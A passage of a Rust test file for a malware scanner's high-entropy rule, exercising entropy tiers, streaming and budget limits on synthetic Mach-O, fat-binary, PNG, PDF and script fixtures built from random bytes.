use super::high_entropy_content::base64_run::next_base64_segment;
use super::high_entropy_content::{
    region_weight, BASE64_PAYLOAD_WEIGHT, CONTAINER_BLOB_WEIGHT, EMBEDDED_BLOB_WEIGHT,
    ENTROPY_THRESHOLD, MIN_BASE64_RUN, PAYLOAD_CORROBORATING_WEIGHT, PAYLOAD_STRUCTURAL_WEIGHT,
    TEXT_ELEVATED_WEIGHT, TEXT_PACKED_WEIGHT,
};
use super::*;
use crate::engine::evaluate::Rule;
use crate::formats::carrier::MAX_PEM_LINE_BYTES;
use crate::formats::textclass::{classify_text, TextClass};
use crate::formats::{macho, png};
use crate::rules::helpers::entropy::{shannon_entropy, TextEntropy};
use crate::rules::helpers::macho_ranges::{budgeted_ranges, payload_regions};
use crate::test_support::write_temp_file;
use crate::{MatchedSignal, RuleOutcome, ScanContext};
use std::ops::Range;

use crate::engine::context::{MAX_CONTENT_BYTES, MAX_STREAM_BYTES};
use crate::rules::helpers::macho_ranges::{escaped_name, MAX_PAYLOAD_REGIONS, PAYLOAD_MIN_BYTES};

use std::path::{Path, PathBuf};

/// `total_len` high-entropy bytes, starting with `magic` — for building
/// a payload that a content-validated carrier check should recognize.
fn magic_prefixed_blob(magic: &[u8], total_len: usize) -> Vec<u8> {
    let mut out = magic.to_vec();
    out.extend(high_entropy_blob(total_len - magic.len()));
    out
}

fn high_entropy_blob(len: usize) -> Vec<u8> {
    crate::test_support::xorshift_bytes(len)
}

/// Uniform over the first `symbols` byte values: entropy is exactly
/// `log2(symbols)` bits/byte.
fn uniform_over(symbols: usize, len: usize) -> Vec<u8> {
    (0..len).map(|i| (i % symbols) as u8).collect()
}

fn text_weight(text: &[u8]) -> Option<i32> {
    let (image, _) = crate::formats::macho::tests_support::synth_macho_64(text);
    let path = write_temp_file("entropy-tier", &image);
    let ctx = ScanContext::load(&path);
    let weight = HighEntropyRule.evaluate(&ctx).unwrap().map(|s| s.weight);
    let _ = std::fs::remove_file(&path);
    weight
}

/// Small samples read low under plug-in entropy (256 random bytes
/// ~7.18); the tier is decided on the bias-corrected value.
#[test]
fn small_packed_text_reaches_the_packed_tier() {
    assert_eq!(
        text_weight(&high_entropy_blob(256)),
        Some(TEXT_PACKED_WEIGHT)
    );
    assert_eq!(
        text_weight(&high_entropy_blob(384)),
        Some(TEXT_PACKED_WEIGHT)
    );
    assert_eq!(
        text_weight(&uniform_over(147, 4096 / 147 * 147)),
        Some(TEXT_ELEVATED_WEIGHT)
    );
}

#[test]
fn macho_text_entropy_tiers() {
    // log2(147) = 7.20, log2(100) = 6.64.
    assert_eq!(text_weight(&uniform_over(100, 6000)), None);
    assert_eq!(
        text_weight(&uniform_over(147, 147 * 40)),
        Some(TEXT_ELEVATED_WEIGHT)
    );
    assert_eq!(
        text_weight(&high_entropy_blob(65536)),
        Some(TEXT_PACKED_WEIGHT)
    );
}

/// A Mach-O whose only slice can't be walked (a duplicate
/// `LC_CODE_SIGNATURE`) is "couldn't check", not clean (§11.8).
#[test]
fn unwalkable_macho_is_not_applicable() {
    let bad = crate::formats::macho::tests_support::synth_macho_64_duplicate_code_signature(
        b"code", None, None,
    );
    let ctx = make_ctx("/x/thin", bad);
    assert!(ctx.macho().is_macho && ctx.macho().images.is_empty());
    assert!(matches!(
        HighEntropyRule.evaluate_with(&ctx, || false),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// A skipped slice makes the rule `NotApplicable` unless a walked slice
/// has a weight-15 match: neither a clean slice nor a corroboration-only
/// one vouches for it (§5.2, §11.8).
#[test]
fn fat_with_a_skipped_slice_needs_a_weight_15_match() {
    let bad = crate::formats::macho::tests_support::synth_macho_64_duplicate_code_signature(
        b"code", None, None,
    );
    let (clean, _) = crate::formats::macho::tests_support::synth_macho_64(b"plain code");
    let ctx = make_ctx(
        "/x/fat",
        crate::formats::macho::tests_support::synth_fat(&[&clean, &bad]),
    );
    assert_eq!(ctx.macho().skipped_slices, 1);
    assert!(matches!(
        HighEntropyRule.evaluate_with(&ctx, || false),
        Err(RuleOutcome::NotApplicable)
    ));

    // A corroboration-only (weight 4) match doesn't vouch for it either.
    let (elevated, _) =
        crate::formats::macho::tests_support::synth_macho_64(&uniform_over(147, 147 * 40));
    let ctx = make_ctx(
        "/x/fat-elevated",
        crate::formats::macho::tests_support::synth_fat(&[&elevated, &bad]),
    );
    assert!(matches!(
        HighEntropyRule.evaluate_with(&ctx, || false),
        Err(RuleOutcome::NotApplicable)
    ));

    let (packed, _) =
        crate::formats::macho::tests_support::synth_macho_64(&high_entropy_blob(65536));
    let ctx = make_ctx(
        "/x/fat2",
        crate::formats::macho::tests_support::synth_fat(&[&packed, &bad]),
    );
    let signal = HighEntropyRule
        .evaluate_with(&ctx, || false)
        .unwrap()
        .unwrap();
    assert_eq!(signal.weight, TEXT_PACKED_WEIGHT);
}

#[test]
fn fat_binary_best_slice_decides_the_text_tier() {
    let (elevated, _) =
        crate::formats::macho::tests_support::synth_macho_64(&uniform_over(147, 147 * 40));
    let (packed, _) =
        crate::formats::macho::tests_support::synth_macho_64(&high_entropy_blob(65536));
    for (tag, slices) in [
        ("elevated-first", [&elevated[..], &packed[..]]),
        ("packed-first", [&packed[..], &elevated[..]]),
    ] {
        let fat = crate::formats::macho::tests_support::synth_fat(&slices);
        let path = write_temp_file(&format!("entropy-tier-fat-{tag}"), &fat);
        let ctx = ScanContext::load(&path);
        let signal = HighEntropyRule.evaluate(&ctx).unwrap().unwrap();
        assert_eq!(signal.weight, TEXT_PACKED_WEIGHT, "{tag}");
        let _ = std::fs::remove_file(&path);
    }
}

fn text_signal(text: &[u8]) -> Option<MatchedSignal> {
    let (image, _) = crate::formats::macho::tests_support::synth_macho_64(text);
    let path = write_temp_file("entropy-signal", &image);
    let ctx = ScanContext::load(&path);
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    let _ = std::fs::remove_file(&path);
    signal
}

/// `low_len` code-like bytes (about 5.6 bits/byte) then `random_len`
/// random bytes: the whole section stays under the elevated gate while
/// a window over the random tail reaches about 8.0.
fn code_then_random(low_len: usize, random_len: usize) -> Vec<u8> {
    let mut text = uniform_over(50, low_len);
    text.extend(high_entropy_blob(random_len));
    text
}

const KIB: usize = 1024;

#[test]
fn packed_region_inside_low_entropy_text_is_elevated() {
    let text = code_then_random(448 * KIB, 96 * KIB);
    assert!(shannon_entropy(&text) < ENTROPY_THRESHOLD);
    let signal = text_signal(&text).expect("the random window should be found");
    assert_eq!(signal.weight, TEXT_ELEVATED_WEIGHT);
    assert!(
        signal.description.contains("window entropy: 8.0"),
        "{}",
        signal.description
    );
}

/// #67: 87% random then 13% zeros reads just under the packed gate
/// whole-section; it must not reach the packed weight.
#[test]
fn padded_packed_payload_is_elevated_not_packed() {
    let total = 512 * KIB;
    let random = total * 87 / 100;
    let mut text = high_entropy_blob(random);
    text.resize(total, 0);
    assert_eq!(text_weight(&text), Some(TEXT_ELEVATED_WEIGHT));
}

#[test]
fn uniform_low_entropy_text_has_no_window_signal() {
    assert_eq!(text_weight(&uniform_over(100, 512 * KIB)), None);
}

#[test]
fn text_under_64kib_gets_no_window_score() {
    let text = code_then_random(56 * KIB, 4 * KIB);
    assert!(shannon_entropy(&text) < ENTROPY_THRESHOLD);
    let mut acc = TextEntropy::new();
    acc.feed(&text);
    assert_eq!(acc.finish().2, None);
    assert_eq!(text_weight(&text), None);
    // Whole-section rules still apply to a short, wholly random section.
    assert_eq!(
        text_weight(&high_entropy_blob(60 * KIB)),
        Some(TEXT_PACKED_WEIGHT)
    );
}

#[test]
fn streamed_windowed_text_matches_the_resident_score() {
    let payload = code_then_random(MAX_CONTENT_BYTES + 512 * KIB, 96 * KIB);
    let (image, range) = crate::formats::macho::tests_support::synth_macho_64(&payload);
    let path = write_temp_file("entropy-window-streamed", &image);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let streamed = HighEntropyRule
        .evaluate(&ctx)
        .unwrap()
        .expect("the window past the 8 MiB capture should be found");
    let (_, resident) = HighEntropyRule
        .macho_signal_from_content(&image, range, None)
        .expect("resident score");
    assert_eq!(streamed.weight, TEXT_ELEVATED_WEIGHT);
    assert_eq!(streamed.weight, resident.weight);
    assert_eq!(streamed.description, resident.description);
    let _ = std::fs::remove_file(&path);
}

#[test]
fn text_entropy_is_independent_of_chunking() {
    let text = code_then_random(300 * KIB, 100 * KIB);
    let finish = |chunks: &mut dyn FnMut(&mut TextEntropy)| {
        let mut acc = TextEntropy::new();
        chunks(&mut acc);
        acc.finish()
    };
    let one = finish(&mut |a| a.feed(&text));
    let odd = finish(&mut |a| text.chunks(7001).for_each(|c| a.feed(c)));
    let path = write_temp_file("entropy-chunking", &text);
    let ctx = ScanContext::load(&path);
    let streamed = finish(&mut |a| {
        assert!(ctx.for_each_window(0..text.len() as u64, 0, |w, _| a.feed(w)));
    });
    let _ = std::fs::remove_file(&path);
    assert!(one.2.is_some());
    assert_eq!(one, odd);
    assert_eq!(one, streamed);
}

#[test]
fn fat_binary_windowed_slice_beats_a_weaker_whole_tier() {
    let (elevated, _) =
        crate::formats::macho::tests_support::synth_macho_64(&uniform_over(147, 147 * 40));
    let (windowed, _) = crate::formats::macho::tests_support::synth_macho_64(&code_then_random(
        448 * KIB,
        96 * KIB,
    ));
    for (tag, slices) in [
        ("elevated-first", [&elevated[..], &windowed[..]]),
        ("windowed-first", [&windowed[..], &elevated[..]]),
    ] {
        let fat = crate::formats::macho::tests_support::synth_fat(&slices);
        let path = write_temp_file(&format!("entropy-fat-window-{tag}"), &fat);
        let ctx = ScanContext::load(&path);
        let signal = HighEntropyRule.evaluate(&ctx).unwrap().unwrap();
        assert_eq!(signal.weight, TEXT_ELEVATED_WEIGHT, "{tag}");
        assert!(signal.description.contains("window entropy"), "{tag}");
        let _ = std::fs::remove_file(&path);
    }
}

#[test]
fn fat_binary_whole_packed_slice_beats_a_windowed_slice() {
    let (packed, _) =
        crate::formats::macho::tests_support::synth_macho_64(&high_entropy_blob(65536));
    let (windowed, _) = crate::formats::macho::tests_support::synth_macho_64(&code_then_random(
        448 * KIB,
        96 * KIB,
    ));
    for (tag, slices) in [
        ("packed-first", [&packed[..], &windowed[..]]),
        ("windowed-first", [&windowed[..], &packed[..]]),
    ] {
        let fat = crate::formats::macho::tests_support::synth_fat(&slices);
        let path = write_temp_file(&format!("entropy-fat-packed-{tag}"), &fat);
        let ctx = ScanContext::load(&path);
        let signal = HighEntropyRule.evaluate(&ctx).unwrap().unwrap();
        assert_eq!(signal.weight, TEXT_PACKED_WEIGHT, "{tag}");
        let _ = std::fs::remove_file(&path);
    }
}

/// A `__TEXT` section whose 8 MiB-clipped prefix is pure low-entropy but
/// whose full range (low prefix + a high-entropy tail past 8 MiB) reaches
/// the elevated tier overall: streaming the whole section, not just the
/// captured prefix, is what makes this fire (§5.2, #45).
#[test]
fn macho_text_past_8mib_is_scored_on_the_whole_section() {
    // LOW_LEN fills the entire captured prefix with zero bytes; HIGH_LEN
    // (divisible by 256) cycles every byte value equally past it, giving
    // an exact combined histogram: 7.293 bits/byte overall (elevated tier)
    // while the zero-only clipped prefix reads as 0.0.
    const LOW_LEN: usize = MAX_CONTENT_BYTES;
    const HIGH_LEN: usize = 40 * 1024 * 1024;
    let mut payload = vec![0u8; LOW_LEN];
    payload.extend((0..HIGH_LEN as u32).map(|i| (i % 256) as u8));
    let full_len = payload.len() as u64;

    let (image_bytes, range) = crate::formats::macho::tests_support::synth_macho_64(&payload);
    let path = write_temp_file("macho-past-8mib", &image_bytes);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated, "fixture must exceed the 8 MiB capture");

    // Confirm the premise: the clipped-to-content prefix alone is below
    // the threshold, so only streaming past it can find the signal.
    let content = ctx.content.as_ref().unwrap();
    let prefix_start = usize::try_from(range.start).unwrap();
    assert!(shannon_entropy(&content[prefix_start..]) < ENTROPY_THRESHOLD);
    assert!(shannon_entropy(&payload) >= ENTROPY_THRESHOLD);

    let signal = HighEntropyRule
        .evaluate(&ctx)
        .unwrap()
        .expect("the whole __TEXT section should clear the threshold");
    assert_eq!(signal.weight, TEXT_ELEVATED_WEIGHT);
    assert!(signal
        .description
        .contains(&format!("over {full_len} bytes")));
    assert!(HighEntropyRule.covers_truncation(&ctx));

    let _ = std::fs::remove_file(&path);
}

/// A stream failure partway through `__TEXT` (the file shrinks after
/// `ScanContext::load`, so reads past the captured prefix start failing)
/// must not discard the score the content-only path would have found in
/// that prefix, and must not claim `covers_truncation` (§10/§11.8).
#[test]
fn stream_failure_falls_back_to_the_content_only_score() {
    const TOTAL_LEN: usize = MAX_CONTENT_BYTES + 1024 * 1024;
    let payload = high_entropy_blob(TOTAL_LEN);
    let (image_bytes, range) = crate::formats::macho::tests_support::synth_macho_64(&payload);
    assert!(
        (range.end - range.start) as usize > MAX_CONTENT_BYTES,
        "the __TEXT range must extend past the prefix to exercise streaming"
    );

    let path = write_temp_file("entropy-stream-failure", &image_bytes);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);

    // Confirm the premise: the in-content portion alone clears the
    // threshold, so the fallback (not the streamed read) is what finds it.
    let content = ctx.content.as_ref().unwrap();
    let start = usize::try_from(range.start).unwrap();
    assert!(shannon_entropy(&content[start..]) >= ENTROPY_THRESHOLD);

    // Shrink the file out from under the already-loaded context: reads
    // past the captured prefix now fail.
    std::fs::OpenOptions::new()
        .write(true)
        .open(&path)
        .unwrap()
        .set_len(8)
        .unwrap();

    let signal = HighEntropyRule
        .evaluate(&ctx)
        .unwrap()
        .expect("the in-prefix portion should still score");
    assert!(signal.description.contains("__TEXT"));
    assert!(!HighEntropyRule.covers_truncation(&ctx));

    let _ = std::fs::remove_file(&path);
}

/// A failed stream leaves only the resident prefix scored: an elevated
/// result there is `NotApplicable`, since the whole section may be
/// packed (§10/§11.8).
#[test]
fn stream_failure_with_an_elevated_prefix_is_not_applicable() {
    const TOTAL_LEN: usize = MAX_CONTENT_BYTES + 1024 * 1024;
    let payload = uniform_over(147, TOTAL_LEN);
    let (image_bytes, _) = crate::formats::macho::tests_support::synth_macho_64(&payload);
    let path = write_temp_file("entropy-stream-failure-elevated", &image_bytes);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    std::fs::OpenOptions::new()
        .write(true)
        .open(&path)
        .unwrap()
        .set_len(8)
        .unwrap();
    assert!(matches!(
        HighEntropyRule.evaluate(&ctx),
        Err(RuleOutcome::NotApplicable)
    ));
    let _ = std::fs::remove_file(&path);
}

/// A fat binary's first slice is small and low-entropy, entirely inside
/// the 8 MiB prefix; its second slice's `__TEXT` is high-entropy and
/// starts past it. Scoring only `images.first()` would miss the second
/// slice entirely (§5.2, #45).
#[test]
fn a_fat_slices_high_entropy_text_past_8mib_is_scored() {
    let (mut first, _) = crate::formats::macho::tests_support::synth_macho_64(&[0u8; 64]);
    // Padding appended past the slice's own declared structure — pushes
    // where the second slice starts in the fat file without touching the
    // first slice's own (small, low-entropy) __TEXT range.
    first.resize(first.len() + MAX_CONTENT_BYTES + 4096, 0);
    let (second, _) =
        crate::formats::macho::tests_support::synth_macho_64(&high_entropy_blob(4096));
    let fat = crate::formats::macho::tests_support::synth_fat(&[&first, &second]);

    let path = write_temp_file("fat-second-text-past-8mib", &fat);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);

    let signal = HighEntropyRule
        .evaluate(&ctx)
        .unwrap()
        .expect("the second slice's high-entropy __TEXT should be found");
    assert!(signal.description.contains("__TEXT"));
    assert!(HighEntropyRule.covers_truncation(&ctx));

    let _ = std::fs::remove_file(&path);
}

/// Same fixture, but the second slice's `__TEXT` stream fails partway
/// (the file shrinks after load): `covers_truncation` must not claim a
/// slice was examined that couldn't be (§10/§11.8).
#[test]
fn a_fat_slices_second_text_stream_failure_does_not_cover_truncation() {
    let (mut first, _) = crate::formats::macho::tests_support::synth_macho_64(&[0u8; 64]);
    first.resize(first.len() + MAX_CONTENT_BYTES + 4096, 0);
    let (second, _) =
        crate::formats::macho::tests_support::synth_macho_64(&high_entropy_blob(4096));
    let fat = crate::formats::macho::tests_support::synth_fat(&[&first, &second]);

    let path = write_temp_file("fat-second-text-stream-failure", &fat);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);

    // Shrink the file out from under the already-loaded context: reads
    // past the captured prefix (the second slice's __TEXT) now fail.
    std::fs::OpenOptions::new()
        .write(true)
        .open(&path)
        .unwrap()
        .set_len(8)
        .unwrap();

    // The unread slice is "couldn't check", not clean or scored (§11.8).
    assert!(matches!(
        HighEntropyRule.evaluate(&ctx),
        Err(RuleOutcome::NotApplicable)
    ));
    assert!(!HighEntropyRule.covers_truncation(&ctx));

    let _ = std::fs::remove_file(&path);
}

/// Images cloned from one synthetic Mach-O with `count` distinct-offset
/// `__TEXT` ranges, each `len` bytes long, plus a context whose declared
/// file length is `file_len`.
fn many_images_ctx(count: u64, len: u64, file_len: u64) -> (ScanContext, Vec<macho::MachOImage>) {
    let (bytes, _) = crate::formats::macho::tests_support::synth_macho_64(&[0u8; 64]);
    let mut ctx = make_ctx("fat", bytes);
    let base = ctx.macho().images[0].clone();
    ctx.file_len = Some(file_len);
    let images = (0..count)
        .map(|i| {
            let mut image = base.clone();
            image.text_range = Some(i * 4096..i * 4096 + len);
            image
        })
        .collect();
    (ctx, images)
}

/// Hostile fat file: 1024 distinct-offset slices each declaring a huge
/// `__TEXT` clipped to EOF. The scored set stays within the total
/// budget and the rest are reported as left out.
#[test]
fn many_overlapping_slice_texts_are_bounded_by_the_total_budget() {
    let file_len = MAX_STREAM_BYTES / 4;
    let (ctx, images) = many_images_ctx(1024, u64::MAX / 2, file_len);
    let (included, all_scored) = budgeted_ranges(&ctx, &images);
    let total: u64 = included.iter().map(|(_, r)| r.end - r.start).sum();
    assert!(total <= MAX_STREAM_BYTES);
    assert!(included.len() < images.len());
    assert!(!all_scored);
}

/// Context holding `content` (high-entropy) with a declared file length
/// of `file_len`, plus a base image to clone `__TEXT` ranges onto.
fn packed_ctx(file_len: u64) -> (ScanContext, macho::MachOImage) {
    let (bytes, _) = crate::formats::macho::tests_support::synth_macho_64(&[0u8; 64]);
    let base = make_ctx("m", bytes).macho().images[0].clone();
    let mut ctx = make_ctx("fat", high_entropy_blob(4096));
    ctx.file_len = Some(file_len);
    (ctx, base)
}

/// One `__TEXT` declared larger than the whole budget: its resident
/// packed prefix is still scored, and coverage is not claimed.
#[test]
fn oversized_text_still_scores_its_resident_prefix() {
    let (ctx, base) = packed_ctx(MAX_STREAM_BYTES + 4096);
    let mut image = base;
    image.text_range = Some(0..MAX_STREAM_BYTES + 4096);
    let images = [image];
    let rule = HighEntropyRule;
    let content = ctx.content.as_ref().unwrap();
    assert!(rule
        .eval_macho_images(&ctx, content, &images)
        .unwrap()
        .is_some());
    assert!(!budgeted_ranges(&ctx, &images).1);
}

/// A decoy first slice declaring a huge `__TEXT` doesn't hide a later,
/// fully resident packed slice.
#[test]
fn decoy_huge_first_slice_does_not_hide_a_resident_packed_slice() {
    let (ctx, base) = packed_ctx(MAX_STREAM_BYTES + 4096);
    let mut decoy = base.clone();
    decoy.text_range = Some(4096..MAX_STREAM_BYTES + 4096);
    let mut packed = base;
    packed.text_range = Some(0..4096);
    let images = [decoy, packed];
    let content = ctx.content.as_ref().unwrap();
    let signal = HighEntropyRule.eval_macho_images(&ctx, content, &images);
    assert!(signal.unwrap().is_some());
}

/// Non-truncated ctx with `content` held, a decoy range that nearly
/// exhausts the budget, and a second range the budget leaves out.
/// `with_resident` adds a resident range scored before the decoy.
fn left_out_range_images(
    content: Vec<u8>,
    with_resident: bool,
) -> (ScanContext, Vec<macho::MachOImage>) {
    let held = content.len() as u64;
    let (mut ctx, base) = packed_ctx(held + MAX_STREAM_BYTES);
    ctx.content = Some(content);
    let resident = if with_resident { held } else { 0 };
    let mut decoy = base.clone();
    decoy.text_range = Some(held..held + MAX_STREAM_BYTES - resident - 100);
    let mut left_out = base.clone();
    left_out.text_range = Some(1..held + MAX_STREAM_BYTES - 50);
    let mut images = vec![decoy, left_out];
    if with_resident {
        let mut first = base;
        first.text_range = Some(0..held);
        images.push(first);
    }
    (ctx, images)
}

/// Non-truncated file whose decoys exhaust the budget and leave a range
/// out: no finding means `NotApplicable`, not clean.
#[test]
fn budget_left_out_range_without_a_match_is_not_applicable() {
    let (ctx, images) = left_out_range_images(vec![0u8; 4096], false);
    assert!(!budgeted_ranges(&ctx, &images).1);
    let content = ctx.content.as_ref().unwrap();
    assert!(matches!(
        HighEntropyRule.eval_macho_images(&ctx, content, &images),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// A finding in an included range stands even when another range was
/// left out by the budget.
#[test]
fn budget_left_out_range_does_not_suppress_a_match() {
    let (ctx, images) = left_out_range_images(high_entropy_blob(4096), true);
    assert!(!budgeted_ranges(&ctx, &images).1);
    let content = ctx.content.as_ref().unwrap();
    let signal = HighEntropyRule.eval_macho_images(&ctx, content, &images);
    assert!(signal.unwrap().is_some());
}

/// An elevated-tier match does not stand over a range the budget left
/// out, but a packed-tier one does (§10/§11.8).
#[test]
fn elevated_match_does_not_stand_over_a_left_out_range() {
    let (ctx, images) = left_out_range_images(uniform_over(147, 4116), true);
    assert!(!budgeted_ranges(&ctx, &images).1);
    let content = ctx.content.as_ref().unwrap();
    assert!(matches!(
        HighEntropyRule.eval_macho_images(&ctx, content, &images),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// Slices clipping to the same absolute range are scored once.
#[test]
fn identical_clipped_ranges_are_deduped() {
    let (ctx, mut images) = many_images_ctx(3, 100, 4096 * 4);
    for image in &mut images {
        image.text_range = Some(0..100);
    }
    let (included, all_scored) = budgeted_ranges(&ctx, &images);
    assert_eq!(included.len(), 1);
    assert!(all_scored);
}

/// A truncated embedded member whose `__TEXT` lies past the capture
/// can't be claimed as covered, even though the clipped range is empty.
#[test]
fn truncated_embedded_text_past_the_capture_does_not_cover_truncation() {
    let (bytes, range) =
        crate::formats::macho::tests_support::synth_macho_64(&high_entropy_blob(4096));
    let cut = bytes[..range.start as usize].to_vec();
    let ctx = ScanContext::from_embedded_bytes("x.pkg!member", cut, true);
    assert!(!ctx.macho().images.is_empty());
    assert!(!HighEntropyRule.covers_truncation(&ctx));
}

/// A truncated file with no Mach-O magic and no text-like structure is
/// opaque-binary territory: never scored, and unread bytes past 8 MiB
/// can't change that, so the rule covers the truncation.
#[test]
fn truncated_opaque_binary_is_not_scored_and_covers_truncation() {
    let path = write_temp_file(
        "opaque-past-8mib",
        &high_entropy_blob(MAX_CONTENT_BYTES + 1024 * 1024),
    );
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);

    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
    assert!(HighEntropyRule.covers_truncation(&ctx));

    let _ = std::fs::remove_file(&path);
}

/// A truncated script/text file stays `Partial` by design: the
/// whole-content and base64 checks only see the captured prefix, so
/// bytes past it could still hide a payload.
#[test]
fn truncated_script_does_not_cover_truncation() {
    let mut content = b"#!/bin/sh\n".to_vec();
    while content.len() <= MAX_CONTENT_BYTES {
        content.extend_from_slice(b"# padding line to keep this script large.\n");
    }
    let path = write_temp_file("script-past-8mib", &content);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);

    assert!(!HighEntropyRule.covers_truncation(&ctx));

    let _ = std::fs::remove_file(&path);
}

#[test]
fn opaque_high_entropy_binary_is_not_scored() {
    // The false positive the old whole-file rule had.
    let ctx = ScanContext {
        path: PathBuf::from("archive.bin"),
        content: Some(high_entropy_blob(4096)),
        file_len: Some(4096),
        ..Default::default()
    };
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

#[test]
fn high_entropy_payload_in_a_script_is_scored() {
    let mut content = b"#!/bin/sh\n# stage two:\n".to_vec();
    content.extend_from_slice(&high_entropy_blob(4096));
    let file_len = Some(content.len() as u64);
    let ctx = ScanContext {
        path: PathBuf::from("dropper.sh"),
        content: Some(content),
        file_len,
        ..Default::default()
    };
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(signal.is_some(), "script with embedded blob should score");
}

/// PNG-headed text then noise, deliberately not well-formed (no CRCs or `IEND`).
fn png_with_text_and_noise() -> Vec<u8> {
    let mut c = b"\x89PNG\r\n\x1a\n".to_vec();
    c.extend_from_slice(&[0, 0, 0, 13]);
    c.extend_from_slice(b"IHDR");
    c.extend_from_slice(&[0, 0, 1, 0, 0, 0, 1, 0, 8, 2, 0, 0, 0]);
    c.extend_from_slice(b"tEXtComment\0");
    c.extend_from_slice(
        "generated by a friendly image editor "
            .repeat(14)
            .as_bytes(),
    );
    c.extend_from_slice(&high_entropy_blob(4096));
    c
}

fn text_with_blob() -> Vec<u8> {
    let mut c = "plain notes about nothing in particular\n"
        .repeat(20)
        .into_bytes();
    c.extend_from_slice(&high_entropy_blob(4096));
    c
}

fn weight_of(path: &str, content: Vec<u8>) -> Option<i32> {
    let ctx = make_ctx(path, content);
    HighEntropyRule.evaluate(&ctx).unwrap().map(|s| s.weight)
}

#[test]
fn png_with_text_metadata_is_demoted() {
    let content = png_with_text_and_noise();
    assert_eq!(
        classify_text(&content, Path::new("a.png")),
        TextClass::Text {
            container_evidence: true
        }
    );
    assert_eq!(weight_of("a.png", content), Some(CONTAINER_BLOB_WEIGHT));
}

/// `len` random bytes behind a valid zlib header.
fn zlib_noise(len: usize) -> Vec<u8> {
    [&[0x78, 0x9c][..], &high_entropy_blob(len)].concat()
}

/// A well-formed PNG: XMP `iTXt` first, then `extra`, an `IDAT` of
/// [`zlib_noise`] and `IEND`.
fn xmp_png(extra: &[Vec<u8>]) -> Vec<u8> {
    let mut c = png::SIGNATURE.to_vec();
    c.extend(png::chunk(
        b"IHDR",
        &[0, 0, 1, 0, 0, 0, 1, 0, 8, 2, 0, 0, 0],
    ));
    let mut xmp = b"XML:com.adobe.xmp\0\0\0\0\0".to_vec();
    xmp.extend_from_slice("<rdf:Description about=''/>\n".repeat(20).as_bytes());
    c.extend(png::chunk(b"iTXt", &xmp));
    for e in extra {
        c.extend_from_slice(e);
    }
    c.extend(png::chunk(b"IDAT", &zlib_noise(8192)));
    c.extend(png::chunk(b"IEND", b""));
    c
}

#[test]
fn wellformed_png_not_scored() {
    let content = xmp_png(&[]);
    assert!(matches!(
        classify_text(&content, Path::new("a.png")),
        TextClass::Text {
            container_evidence: true
        }
    ));
    assert_eq!(weight_of("a.png", content), None);
}

#[test]
fn png_private_chunk_scored() {
    let content = xmp_png(&[png::chunk(b"stEg", &high_entropy_blob(4096))]);
    assert_eq!(weight_of("a.png", content), Some(CONTAINER_BLOB_WEIGHT));
}

#[test]
fn malformed_png_still_scored() {
    let good = xmp_png(&[]);
    let mut trailing = good.clone();
    trailing.extend_from_slice(&high_entropy_blob(64));
    let mut bad_crc = good.clone();
    let last_crc = bad_crc.len() - 4 - 12;
    bad_crc[last_crc] ^= 1;
    let truncated = good[..good.len() - 12].to_vec();
    let mut dup_ihdr = good[..33].to_vec();
    dup_ihdr.extend_from_slice(&good[8..]);
    let bad_zlib = xmp_png(&[png::chunk(b"zTXt", b"Comment\0\0\x78\x9dzz")]);
    for content in [trailing, bad_crc, truncated, dup_ihdr, bad_zlib] {
        assert_eq!(weight_of("a.png", content), Some(CONTAINER_BLOB_WEIGHT));
    }
}

#[test]
fn truncated_scan_png_scored() {
    let mut ctx = make_ctx("a.png", xmp_png(&[]));
    ctx.truncated = true;
    ctx.file_len = Some(1 << 30);
    let signal = HighEntropyRule.evaluate(&ctx).unwrap().unwrap();
    assert_eq!(signal.weight, CONTAINER_BLOB_WEIGHT);
}

#[test]
fn png_base64_still_scored() {
    let mut text = b"Comment\0".to_vec();
    text.extend_from_slice(base64_encode(&high_entropy_blob(2048)).as_bytes());
    let content = xmp_png(&[png::chunk(b"tEXt", &text)]);
    assert_eq!(weight_of("a.png", content), Some(BASE64_PAYLOAD_WEIGHT));
}

#[test]
fn pdf_with_binary_stream_is_demoted() {
    let mut content = b"%PDF-1.7\n".to_vec();
    content.extend_from_slice(
        "1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
            .repeat(12)
            .as_bytes(),
    );
    content.extend_from_slice(b"stream\n");
    content.extend_from_slice(&high_entropy_blob(4096));
    content.extend_from_slice(b"\nendstream\n");
    assert_eq!(weight_of("a.pdf", content), Some(CONTAINER_BLOB_WEIGHT));
}

#[test]
fn extensionless_text_with_blob_keeps_full_weight() {
    assert_eq!(
        weight_of("notes", text_with_blob()),
        Some(EMBEDDED_BLOB_WEIGHT)
    );
}

#[test]
fn txt_with_blob_keeps_full_weight() {
    assert_eq!(
        weight_of("notes.txt", text_with_blob()),
        Some(EMBEDDED_BLOB_WEIGHT)
    );
}

#[test]
fn shebang_script_with_nul_is_never_demoted() {
    let mut content = b"#!/bin/sh\n\0".to_vec();
    content.extend_from_slice(&high_entropy_blob(4096));
    assert_eq!(weight_of("x", content), Some(EMBEDDED_BLOB_WEIGHT));
}

#[test]
fn script_extension_with_nul_is_never_demoted() {
    let mut content = b"echo hi\n\0".to_vec();
    content.extend_from_slice(&high_entropy_blob(4096));
    assert_eq!(weight_of("x.sh", content), Some(EMBEDDED_BLOB_WEIGHT));
}

#[test]
fn nul_past_the_prefix_is_not_evidence() {
    let mut content = "plain notes about nothing in particular\n"
        .repeat(20)
        .into_bytes();
    assert!(content.len() > 512);
    content.push(0);
    content.extend_from_slice(&high_entropy_blob(4096));
    assert_eq!(weight_of("notes", content), Some(EMBEDDED_BLOB_WEIGHT));
}

#[test]
fn truncated_text_headed_file_with_nul_does_not_cover_truncation() {
    let mut content = b"header\0 of a text-looking file\n".to_vec();
    while content.len() <= MAX_CONTENT_BYTES {
        content.extend_from_slice(b"padding line to keep this file large.\n");
    }
